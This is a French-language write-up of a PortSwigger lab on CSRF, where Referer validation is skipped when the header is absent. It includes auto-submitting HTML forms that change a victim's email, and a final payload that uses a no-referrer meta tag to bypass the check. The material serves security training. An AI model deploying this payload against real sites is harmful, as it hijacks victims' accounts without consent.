---
icon: repeat
---

# CSRF — Validation du header Referer (si présent)

### CSRF where Referer validation depends on header being present

{% embed url="https://portswigger.net/web-security/csrf/bypassing-referer-based-defenses/lab-referer-validation-depends-on-header-being-present" %}

La fonctionnalité de changement d'email de ce laboratoire est vulnérable à une attaque CSRF. Le serveur tente de bloquer les requêtes cross-domain en vérifiant l’en-tête **Referer**, mais il existe une gestion de repli (fallback) insecure qui accepte la requête si l’en-tête Referer est absent.

* Compte recommandée : `wiener:peter` (utiliser ce compte pour reproduire le scénario depuis la victime).

Le serveur vérifie le champ **Referer** pour savoir d’où provient la requête et rejette les requêtes dont le Referer n’est pas celui du site.

<figure><img src="../../.gitbook/assets/image (376).png" alt="" width="543"><figcaption></figcaption></figure>

* En envoyant un formulaire POST depuis le serveur d’exploit, la réponse renvoie : **"Invalid referer header"** — la vérification fonctionne lorsque le header est présent et incorrect.

```html
<form class="login-form" name="change-email-form" action="https://0a2300750347b0c680ee030e005f0042.web-security-academy.net/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="hacked@jord4n.pro">
</form>

<script>

document.forms[0].submit();
</script>
```

`"Invalid referer header"`

<figure><img src="../../.gitbook/assets/image (377).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (378).png" alt=""><figcaption></figcaption></figure>

Toutefois, si la requête arrive **sans** en-tête Referer, le serveur accepte la requête (comportement de repli dangereux).

<figure><img src="../../.gitbook/assets/image (379).png" alt=""><figcaption></figcaption></figure>

#### Méthode d’exploitation (principe)

1. Héberger une page sur le serveur d’exploit qui soumet un formulaire POST vers `/my-account/change-email` avec l’email attaquant.
2. Forcer la page exploit à **supprimer** l’en-tête Referer du navigateur afin que la validation échoue en tant que blocage (puisque le serveur accepte l’absence de Referer).
3. Une manière simple pour demander au navigateur de ne pas envoyer de Referer est d’ajouter une balise `<meta name="referrer" content="no-referrer">` dans la page d’exploit avant de soumettre le formulaire.

```html
<head>
   <meta name="referrer" content="no-referrer">
</head>
<form class="login-form" name="change-email-form" action="https://0a2300750347b0c680ee030e005f0042.web-security-academy.net/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="hacked@jord4n.pro">
</form>

<script>

document.forms[0].submit();
</script>
```
